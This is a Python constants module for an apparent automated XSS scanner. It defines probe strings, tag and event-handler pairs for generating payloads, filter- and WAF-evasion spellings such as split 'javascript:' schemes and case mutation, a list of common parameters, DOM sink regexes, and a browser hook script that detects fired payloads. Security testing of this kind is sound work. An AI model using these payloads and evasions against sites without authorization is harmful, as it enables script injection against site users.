"""
Shared constants, probe vocabularies, context mappings, and pre-compiled regexes
for the XSS skill pipeline.
"""
from __future__ import annotations

import re

DEFAULT_UA: str = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
)

MARKER_START: str = "testing1"
MARKER_END: str = "testing2"
NUMERIC_PROBE_MARKER: str = "90197752"
SEPARATOR: str = "x"  # Legacy fallback separator for pre-indexed logs
PLACEHOLDER: str = "{xss_testing}"
MARKER_TEMPLATE: str = "vvm{id}"

PROBE_CHARS: frozenset[str] = frozenset("'\"<>/\\")
DIALOG_FUNCS: tuple[str, ...] = ("alert", "confirm", "prompt", "print")
GLOBAL_OBJECTS: tuple[str, ...] = ("self", "window", "globalThis", "top", "frames")
SINK_FALLBACK_FUNCS: tuple[str, ...] = (
    "eval",
    "setTimeout",
    "Function",
    "fetch",
    "open",
)

# Layer A: 6 fundamental syntactic characters
CHARACTERS: list[tuple[str, str]] = [
    ("single_quote", "'"),
    ("double_quote", '"'),
    ("greater_than", ">"),
    ("less_than", "<"),
    ("slash", "/"),
    ("backslash", "\\"),
]

# Layer B/C (--probe2): keyword, junction, case, and normalization probes
KEYWORDS: list[tuple[str, str]] = [
    ("parentheses", "()"),
    ("backtick", "`"),
    ("alert", "alert"),
    ("confirm", "confirm"),
    ("prompt", "prompt"),
    ("script_tag", "<script>"),
    ("javascript_proto", "javascript:"),
    ("onerror", "onerror"),
    ("img_tag", "<img>"),
    ("entity_lt", "&lt;"),
    ("char_ref", "&#101;"),
    ("srcdoc", "srcdoc"),
    ("onload", "onload"),
    ("ontoggle", "ontoggle"),
    ("autofocus", "autofocus"),
    ("onfocus", "onfocus"),
    ("print", "print"),
    ("svg_tag", "<svg>"),
    ("details_tag", "<details>"),
    ("body_tag", "<body>"),
    ("iframe_tag", "<iframe>"),
    # Junction probes: WAF signatures fire on combinations, not atoms
    ("call_alert", "alert(1)"),
    ("call_confirm", "confirm(1)"),
    ("call_prompt", "prompt(1)"),
    ("call_print", "print()"),
    ("tick_alert", "alert`1`"),
    ("tick_confirm", "confirm`1`"),
    ("tick_prompt", "prompt`1`"),
    ("tick_print", "print`1`"),
    ("pair_img_onerror", "img onerror"),
    ("pair_svg_onload", "svg onload"),
    ("pair_details_ontoggle", "details ontoggle"),
    ("pair_body_onload", "body onload"),
    ("pair_iframe_onload", "iframe onload"),
    ("close_script", "</script"),
    ("close_title", "</title"),
    ("close_textarea", "</textarea"),
    ("close_noscript", "</noscript"),
    ("close_style", "</style"),
    ("close_iframe", "</iframe"),
    ("js_break_squote", "'-alert(1)-"),
    ("js_break_dquote", '"-alert(1)-'),
    ("proto_href", "href=javascript:"),
    # Case-mutation probes: cheap WAFs sign lowercase only
    ("case_script", "ScRiPt"),
    ("case_onload", "OnLoAd"),
    ("case_proto", "JaVaScRiPt:"),
    # Context-syntax probes for comment/template-literal/statement escapes
    ("space", " "),
    ("semicolon", ";"),
    ("braces", "{}"),
    ("newline", "\n"),
    # ASCII-whitespace attribute-separator probes — HTML5 also terminates
    # unquoted attribute values on TAB/FF (and LF via `newline`), so
    # `<img\tonerror=…>` parses while a space-shaped `img onerror` signature
    # does not fire. Emission happens only when the `space` junction failed.
    ("tab_sep", "\t"),
    ("ff_sep", "\x0c"),
    ("comment_close", "*/"),
    ("interp", "${"),
    # Join-operator probes for the `{q} OP fn OP {q}` js-string family —
    # a stripped operator leaves an unparseable `''fn''` composite, so each
    # emitted variant must be gated on its operator's survival.
    ("minus", "-"),
    ("plus", "+"),
    ("star", "*"),
    ("pipe", "|"),
    ("amp", "&"),
    ("caret", "^"),
    ("comma", ","),
    ("bang", "!"),
    ("eq", "="),
    ("percent", "%"),
    ("quest", "?"),
    ("dot", "."),
    # Char-ref spelling variants
    ("hex_ref", "&#x65;"),
    ("nosemi_ref", "&#x65"),
    # Multi-decode & Unicode NFKC normalization probes
    ("double_url_lt", "%3c"),
    ("fullwidth_lt", "\uff1c"),
    # Extended auto-fire tag/event vocabulary (HTML Standard event-handler set).
    # Only vectors verified to fire WITHOUT user interaction qualify —
    # `marquee onstart`, `onpagereveal`/`onpageswap`, and `onbeforetoggle`
    # were tested and dropped: they never fire in a plain page load
    # (see case "xss with special attributes.md"), so emitting them was a
    # false-V source.
    ("video_tag", "<video>"),
    ("audio_tag", "<audio>"),
    ("input_tag", "<input>"),
    ("keygen_tag", "<keygen>"),
    ("select_tag", "<select>"),
    ("textarea_tag", "<textarea>"),
    ("xss_tag", "<xss>"),
    ("animate_tag", "<svg><animate"),
    ("onpageshow", "onpageshow"),
    ("onloadstart", "onloadstart"),
    ("onbegin", "onbegin"),
    ("onfocusin", "onfocusin"),
    ("pair_video_onerror", "video onerror"),
    ("pair_audio_onerror", "audio onerror"),
    ("pair_video_onloadstart", "video onloadstart"),
    ("pair_audio_onloadstart", "audio onloadstart"),
    ("pair_body_onpageshow", "body onpageshow"),
    ("pair_animate_onbegin", "animate onbegin"),
    ("pair_input_onerror", "input onerror"),
    ("pair_script_onerror", "script onerror"),
    ("pair_keygen_onfocus", "keygen onfocus"),
    ("pair_select_onfocus", "select onfocus"),
    ("pair_textarea_onfocus", "textarea onfocus"),
    ("pair_xss_onfocus", "xss onfocus"),
    ("pair_keygen_onfocusin", "keygen onfocusin"),
    ("pair_select_onfocusin", "select onfocusin"),
    ("pair_textarea_onfocusin", "textarea onfocusin"),
    ("pair_xss_onfocusin", "xss onfocusin"),
    # `javascript:` scheme-split probes — URL parsers remove *raw* ASCII TAB/LF
    # before scheme parsing, so `java<TAB>script:` normalizes to `javascript:`
    # while evading a `javascript:` substring needle. Entity/char-ref spellings
    # only decode inside HTML attribute values; raw TAB also survives inside JS
    # string literals (raw LF terminates JS strings — attribute values only).
    # Percent spellings (`java%09script:`) were verified dead: `%` ends scheme
    # parsing per the URL Standard, so they are not probed/emitted.
    ("java_tab_ent", "java&Tab;script:"),
    ("java_nl_ent", "java&NewLine;script:"),
    ("java_tab_ref", "java&#x09;script:"),
    ("java_nl_ref", "java&#x0A;script:"),
    ("java_raw_tab", "java\tscript:"),
    ("java_raw_nl", "java\nscript:"),
    # `data:` URL probes — text/html executes inside iframe/object/frame src,
    # text/javascript inside <script src>. Top-level navigation to `data:` is
    # blocked by all current engines, so `href`/`action`/DOM `location=`
    # values are never emitted.
    ("data_proto", "data:"),
    ("data_html", "data:text/html"),
    ("data_js", "data:text/javascript"),
    ("object_tag", "<object>"),
    # Consuming-container close probes for the remaining rawtext/inert
    # elements (xmp/noembed/noframes are rawtext; template contents are an
    # inert DocumentFragment — `</template>` breakout still works).
    # Word-vocabulary tag probes (spell-check family) — placed before the
    # unclosed `</` close_* block so their `>` cannot be swallowed by a
    # `</\w+[^>]*>` forward-regex match on a preceding close probe.
    ("title_tag", "<title>"),
    ("form_tag", "<form>"),
    ("main_tag", "<main>"),
    ("close_xmp", "</xmp"),
    ("close_noembed", "</noembed"),
    ("close_noframes", "</noframes"),
    ("close_template", "</template"),
    # Spell-check / dictionary vocabulary — English words that double as tag
    # and event-handler tokens survive word-validation filters where
    # nonce-looking tokens (onerror/onfocus/svg) get rewritten or rejected.
    # None of these handlers auto-fire; payloads are emitted only when the
    # word probe survived and non-word alternatives failed.
    ("oncut", "oncut"),
    ("oncopy", "oncopy"),
    ("onblur", "onblur"),
    ("onshow", "onshow"),
    ("onplay", "onplay"),
    ("onhelp", "onhelp"),
    ("ondrag", "ondrag"),
    ("ondrop", "ondrop"),
    ("onreset", "onreset"),
    ("onsubmit", "onsubmit"),
    ("onsearch", "onsearch"),
    # Format-gate probes — reflect only when the input must satisfy a strict
    # format (PHP FILTER_VALIDATE_EMAIL / FILTER_VALIDATE_URL and similar).
    # `email_quote` is itself a valid RFC 5321 quoted-local-part address, so
    # it survives email validators while carrying a `"` breakout char.
    ("email_form", "a@b.co"),
    ("email_quote", '"x"@b.co'),
    ("url_form", "http://a.b"),
    ("url_java", "javascript://a.b"),
]

# Grammar primitives (XSStrike genGen model). `tag` holds the literal open-tag
# markup (so `"svg><animate"` emits `<svg><animate …>`); each `deps` entry is a
# KEYWORDS probe name that must all survive for the pair to be emitted.
TAG_HANDLERS: list[tuple[str, str, str, tuple[str, ...]]] = [
    ("img", "onerror", "src=x", ("img_tag", "onerror", "pair_img_onerror")),
    ("svg", "onload", "", ("svg_tag", "onload", "pair_svg_onload")),
    ("details", "ontoggle", "open", ("details_tag", "ontoggle", "pair_details_ontoggle")),
    ("body", "onload", "", ("body_tag", "onload", "pair_body_onload")),
    ("iframe", "onload", "", ("iframe_tag", "onload", "pair_iframe_onload")),
    ("video", "onerror", "src=x", ("video_tag", "onerror", "pair_video_onerror")),
    ("audio", "onerror", "src=x", ("audio_tag", "onerror", "pair_audio_onerror")),
    ("video", "onloadstart", "src=x", ("video_tag", "onloadstart", "pair_video_onloadstart")),
    ("audio", "onloadstart", "src=x", ("audio_tag", "onloadstart", "pair_audio_onloadstart")),
    ("body", "onpageshow", "", ("body_tag", "onpageshow", "pair_body_onpageshow")),
    ("svg><animate", "onbegin", "attributeName=x", ("animate_tag", "onbegin", "pair_animate_onbegin")),
    ("input", "onerror", "type=image src=x", ("input_tag", "onerror", "pair_input_onerror")),
    ("script", "onerror", "src=x", ("script_tag", "onerror", "pair_script_onerror")),
    ("keygen", "onfocus", "autofocus", ("keygen_tag", "onfocus", "pair_keygen_onfocus", "autofocus")),
    ("select", "onfocus", "autofocus", ("select_tag", "onfocus", "pair_select_onfocus", "autofocus")),
    ("textarea", "onfocus", "autofocus", ("textarea_tag", "onfocus", "pair_textarea_onfocus", "autofocus")),
    ("xss", "onfocus", "autofocus tabindex=1", ("xss_tag", "onfocus", "pair_xss_onfocus", "autofocus")),
    ("keygen", "onfocusin", "autofocus", ("keygen_tag", "onfocusin", "pair_keygen_onfocusin", "autofocus")),
    ("select", "onfocusin", "autofocus", ("select_tag", "onfocusin", "pair_select_onfocusin", "autofocus")),
    ("textarea", "onfocusin", "autofocus", ("textarea_tag", "onfocusin", "pair_textarea_onfocusin", "autofocus")),
    ("xss", "onfocusin", "autofocus tabindex=1", ("xss_tag", "onfocusin", "pair_xss_onfocusin", "autofocus")),
]

CONSUMING_TAGS: list[str] = [
    "noscript",
    "style",
    "title",
    "textarea",
    "iframe",
    "script",
    "xmp",
    "noembed",
    "noframes",
    "template",
]

RAWTEXT_CONTAINERS: tuple[str, ...] = (
    "noscript",
    "style",
    "title",
    "textarea",
    "xmp",
    "noembed",
    "noframes",
    "template",
    "iframe",
)

# Containers whose contents are literal raw text — the nested-consuming trick
# (`<{tag}><img title="…</{tag}>…">`) works only here because the `</{tag}>`
# inside the injected attribute text still terminates the element. `<template>`
# contents are a real (inert) DOM, not rawtext, so the trick does not apply.
RAWTEXT_TRICK_TAGS: frozenset[str] = frozenset(
    {"noscript", "style", "title", "textarea", "xmp", "noembed", "noframes",
     "iframe", "script"}
)

INERT_DOM_CONTAINERS: tuple[str, ...] = (
    "textarea",
    "title",
    "xmp",
    "noembed",
    "noscript",
    "template",
    "style",
)

# HTML elements that are natively focusable via `autofocus` without requiring
# an explicit `tabindex` attribute. Non-focusable elements (`<div>`, `<span>`,
# `<p>`, `<img>`, ...) need `tabindex=1` or `oncontentvisibilityautostatechange`.
FOCUSABLE_TAGS: frozenset[str] = frozenset(
    {"input", "select", "textarea", "button", "keygen"}
)

# Tag-specific auto-fire attributes for in-attribute injection when `<` and `>`
# are blocked (`attr` context): `(event_name, extra_attr, kw_gate)`.
TAG_NATIVE_ATTR_HANDLERS: dict[str, tuple[str, str, str]] = {
    "img": ("onerror", "src=x", "onerror"),
    "video": ("onerror", "src=x", "onerror"),
    "audio": ("onerror", "src=x", "onerror"),
    "source": ("onerror", "src=x", "onerror"),
    "body": ("onload", "", "onload"),
    "iframe": ("onload", "", "onload"),
    "svg": ("onload", "", "onload"),
    "object": ("onload", "", "onload"),
    "embed": ("onload", "", "onload"),
}

INERT_SCRIPT_SINKS: tuple[str, ...] = (
    "innerhtml",
    "outerhtml",
    "insertadjacenthtml",
    "createcontextualfragment",
)

GEN_EV: dict[str, str] = {
    "onload": "gen_handler",
    "onerror": "gen_h_error",
}

# `(probe_key, scheme prefix)` — `javascript:` spellings that normalize back to
# `javascript:` at URL parse time. `java_raw_*` entries contain literal TAB/LF:
# they are only valid inside *quoted* attribute values (whitespace terminates
# unquoted ones) and `java_raw_tab` is the only spelling legal inside JS
# string literals (LF terminates the literal).
JAVA_SPLIT_PROTOS: tuple[tuple[str, str], ...] = (
    ("java_tab_ent", "java&Tab;script:"),
    ("java_nl_ent", "java&NewLine;script:"),
    ("java_tab_ref", "java&#x09;script:"),
    ("java_nl_ref", "java&#x0A;script:"),
    ("java_raw_tab", "java\tscript:"),
    ("java_raw_nl", "java\nscript:"),
)

INNER_QUOTE_CTXS: tuple[str, ...] = (
    "attr_handler",
    "attr_url",
    "attr_srcdoc",
    "js_string",
)

# Map context description fragments -> normalized internal context key
CONTEXT_MAP: list[tuple[str, str]] = [
    ("attribute event-handler value", "attr_handler"),
    ("attribute srcdoc value", "attr_srcdoc"),
    ("attribute url value", "attr_url"),
    ("attribute value", "attr"),
    ("javascript line comment", "js_lcomment"),
    ("javascript block comment", "js_bcomment"),
    ("javascript template literal", "js_template"),
    ("javascript raw", "js_raw"),
    ("javascript string", "js_string"),
    ("inside noscript", "consuming:noscript"),
    ("inside style", "consuming:style"),
    ("inside title", "consuming:title"),
    ("inside textarea", "consuming:textarea"),
    ("inside iframe", "consuming:iframe"),
    ("inside script", "consuming:script"),
    ("inside xmp", "consuming:xmp"),
    ("inside noembed", "consuming:noembed"),
    ("inside noframes", "consuming:noframes"),
    ("inside template", "consuming:template"),
    ("html comment", "comment"),
    ("html body", "html"),
]

# Curated case-library references (confidence-10 knowledge source)
CASE_REF: dict[str, str] = {
    "breakout_tag": "xss inside an attribute value inside a tag without angle brackets encoded.md",
    "attr_inject": "xss inside an attribute value inside a tag.md",
    "js_breakout": "xss into javascript string without angle brackets encoded.md",
    "js_string_exec": "xss into javascript string with angle brackets encoded.md",
    "tag_breakout": "xss inside a tag.md",
    "body_direct": "xss without encoding and filtering.md",
    "gt_missing": "xss without greater than.md",
    "comment_break": "xss with consuming tags.md",
    "protocol": "xss with javascript protocol.md",
    "obfuscation": "xss with obfuscation.md",
    "special_attrs": "xss with special attributes.md",
    "tag_removed": "xss tag removed.md",
    "no_parens": "xss without parentheses.md",
}

DOM_SINK_CTX: dict[str, str] = {
    "document.write": "dom sink: document.write (html body)",
    "document.writeln": "dom sink: document.writeln (html body)",
    "innerHTML": "dom sink: innerHTML (html body)",
    "eval": "dom sink: eval (javascript raw)",
    "setTimeout(string)": "dom sink: setTimeout(string) (javascript raw)",
}

DOM_JS_SINKS: tuple[str, ...] = (
    "eval",
    "setTimeout(string)",
    "setInterval(string)",
    "Function",
)

DOM_URL_SINKS: tuple[str, ...] = (
    "location.assign",
    "location.replace",
    "window.open",
    "location",
)

# Curated high-signal parameter names for bucketed hidden-parameter mining
COMMON_PARAMS: list[str] = [
    "q", "s", "search", "query", "keyword", "keywords", "id", "page",
    "url", "redirect", "next", "return", "returnUrl", "callback", "cb",
    "jsonp", "name", "user", "username", "msg", "message", "error", "err",
    "title", "text", "body", "content", "html", "data", "input", "val",
    "value", "view", "template", "tpl", "file", "path", "folder", "dir",
    "lang", "locale", "type", "cat", "category", "sort", "order", "filter",
    "ref", "source", "src", "dest", "target", "action", "cmd", "debug",
    "test", "echo", "tag", "term", "token", "code", "email", "key", "item",
    "out", "format", "style", "theme", "color", "label", "comment", "note",
]

# Pre-compiled regexes for DOM source & sink analysis
DOM_PARAM_RE = re.compile(r"""\.(?:get|getAll|has)\(\s*["']([\w-]+)["']""")
DOM_SEARCH_RE = re.compile(
    r"location\.search\b|location\.href\b|document\.(?:URL|documentURI)\b"
)
DOM_HASH_RE = re.compile(r"location\.hash\b")
DOM_PATH_RE = re.compile(r"location\.pathname\b")
CALLBACK_RE = re.compile(
    r"^(callback|cb|jsonp|jsonpcallback|json_callback|jsonpcb|call|"
    r"func|method|cbfn|onload)$",
    re.I,
)
POSTMSG_RE = re.compile(r"""addEventListener\(\s*["']message["']|\.onmessage\s*=""")

SURFACE_SINKS: dict[str, re.Pattern[str]] = {
    "innerHTML": re.compile(r"\.innerHTML\s*="),
    "outerHTML": re.compile(r"\.outerHTML\s*="),
    "document.write": re.compile(r"document\.write(?:ln)?\s*\("),
    "eval()": re.compile(r"\beval\s*\("),
    "new Function()": re.compile(r"new\s+Function\s*\("),
    "setTimeout(string)": re.compile(r"""setTimeout\s*\(\s*["']"""),
    "insertAdjacentHTML": re.compile(r"insertAdjacentHTML\s*\("),
    ".html()": re.compile(r"\.html\s*\("),
}

DOM_SRC_HINT_RE = re.compile(
    r"location\.(?:search|hash|href|pathname|host(?:name)?|port|protocol)\b"
    r"|document\.(?:URL|URLUnencoded|documentURI|baseURI|referrer|cookie)\b"
    r"|window\.name\b|localStorage|sessionStorage"
    r"|event\.data\b|onmessage\b|addEventListener\s*\(\s*['\"]message"
)

DOM_SINK_HINT_RE = re.compile(
    r"document\.(?:write|writeln|open)\b|\.(?:inner|outer)HTML\b"
    r"|insertAdjacentHTML\b|createContextualFragment\b|\.srcdoc\b"
    r"|\beval\s*\(|new\s+Function\b|set(?:Timeout|Interval)\s*\(\s*['\"]"
    r"|location\.(?:assign|replace)\s*\(|\bwindow\.open\s*\(|\.location\s*="
    r"|setAttribute\s*\(\s*['\"]on\w+"
    r"|\$\.(?:parseHTML|globalEval)\s*\("
    r"|\.(?:html|append|prepend|after|before|replaceWith|replaceAll"
    r"|insertAfter|insertBefore|wrap(?:Inner|All)?)\s*\("
)

# Playwright init script injected before any page script runs
RENDER_HOOK_JS: str = """
window.__sinks = [];
window.__fired = [];
try {
  const rec = (n, a) => { try { window.__sinks.push([n, String(a).slice(0, 2000)]); } catch (e) {} };
  const _dw = document.write.bind(document);
  document.write = s => { rec("document.write", s); return _dw(s); };
  const _dwl = document.writeln.bind(document);
  document.writeln = s => { rec("document.writeln", s); return _dwl(s); };
  for (const [proto, prop, label] of [
      [Element.prototype, "innerHTML", "innerHTML"],
      [Element.prototype, "outerHTML", "outerHTML"],
      [HTMLIFrameElement.prototype, "srcdoc", "srcdoc"]]) {
    try {
      const d = Object.getOwnPropertyDescriptor(proto, prop);
      if (d && d.set) {
        Object.defineProperty(proto, prop, {
          configurable: true, enumerable: d.enumerable,
          get: d.get ? function () { return d.get.call(this); } : undefined,
          set: function (v) { rec(label, v); return d.set.call(this, v); }
        });
      }
    } catch (e) {}
  }
  try {
    const _iah = Element.prototype.insertAdjacentHTML;
    Element.prototype.insertAdjacentHTML = function (p, v) {
      rec("insertAdjacentHTML", v); return _iah.call(this, p, v);
    };
  } catch (e) {}
  try {
    const _rcf = Range.prototype.createContextualFragment;
    Range.prototype.createContextualFragment = function (v) {
      rec("createContextualFragment", v); return _rcf.call(this, v);
    };
  } catch (e) {}
  try {
    const _sa = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function (n, v) {
      if (/^on/i.test(String(n))) rec("setAttribute:" + n, v);
      return _sa.call(this, n, v);
    };
  } catch (e) {}
  const _ev = window.eval;
  window.eval = s => { rec("eval", s); return _ev(s); };
  for (const t of ["setTimeout", "setInterval"]) {
    try {
      const orig = window[t];
      window[t] = (f, ms, ...r) => typeof f === "string"
        ? (rec(t + "(string)", f), orig(f, ms, ...r)) : orig(f, ms, ...r);
    } catch (e) {}
  }
  try {
    const _Fn = window.Function;
    window.Function = function (...a) {
      rec("Function", a.join(";")); return _Fn.apply(this, a);
    };
    window.Function.prototype = _Fn.prototype;
  } catch (e) {}
  for (const t of ["assign", "replace"]) {
    try {
      const orig = location[t].bind(location);
      location[t] = u => { rec("location." + t, u); return orig(u); };
    } catch (e) {}
  }
  try {
    const _wo = window.open;
    window.open = (u, n, f) => { rec("window.open", u); return _wo(u, n, f); };
  } catch (e) {}
  for (const n of ["alert", "confirm", "prompt", "print"]) {
    window[n] = a => { window.__fired.push(n + "(" + String(a === undefined ? "" : a) + ")"); return true; };
  }
} catch (e) {}
"""
